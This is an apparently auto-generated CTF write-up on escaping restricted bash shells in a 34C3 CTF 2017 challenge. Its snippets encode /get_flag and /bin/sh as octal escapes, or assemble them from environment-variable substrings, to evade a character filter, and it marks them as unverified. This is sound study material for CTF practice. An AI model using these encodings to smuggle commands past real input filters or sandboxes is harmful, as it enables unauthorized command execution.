# CTF Misc - Bash Jails & Restricted Shells - Bash Jail Bypass via $'...' Octal Encoding (34C3 CTF 2017)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8DE44C5A43EB4EA8`
> Repository: ljagiello/ctf-skills
> Original path: ctf-misc/bashjails.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-misc/bashjails.md#bash-jail-bypass-via-octal-encoding-34c3-ctf-2017
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF Skills
**Difficulty:** 

## Description

When a-z, *, ?, . are banned, use $'...' ANSI-C quoting with octal escapes:

## Concept

Apply the documented Bash Jail Bypass via $'...' Octal Encoding (34C3 CTF 2017) technique when a challenge shows the same pattern.

## Objective

Apply the documented Bash Jail Bypass via $'...' Octal Encoding (34C3 CTF 2017) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 2/2 snippets parsed; none executed.

## Indicators

- When a-z, *, ?, . are banned, use $'...' ANSI-C quoting with octal escapes:
- Bash Jail Bypass via $'...' Octal Encoding (34C3 CTF 2017)

## Phases

### analysis: Recognize Bash Jail Bypass via $'...' Octal Encoding (34C3 CTF 2017)

When a-z, *, ?, . are banned, use $'...' ANSI-C quoting with octal escapes:

### exploitation: Bash Jail Bypass via $'...' Octal Encoding (34C3 CTF 2017)

Apply the documented bash jail bypass via $'...' octal encoding (34c3 ctf 2017) technique with challenge-specific parameters and inspect the result.

```bash
# Encode /get_flag as octal
__=$'\057\147\145\164\137\146\154\141\147'
$__  # executes /get_flag

# Or encode any command character by character:
# /bin/sh = $'\057\142\151\156\057\163\150'
```

### analysis: Bash Jail Bypass via $'...' Octal Encoding (34C3 CTF 2017) (implementation 2)

Apply the documented bash jail bypass via $'...' octal encoding (34c3 ctf 2017) technique with challenge-specific parameters and inspect the result.

```bash
# ${VARIABLE:START:LENGTH} extracts substrings
# Build command from $PATH, $HOME, $OSTYPE, $HOSTNAME:
/${OSTYPE:6:1}${HOSTNAME:2:1}${HOME:1:1}_${HOSTNAME:9:1}${PATH:5:1}...
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-misc/bashjails.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-misc/bashjails.md#bash-jail-bypass-via-octal-encoding-34c3-ctf-2017

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
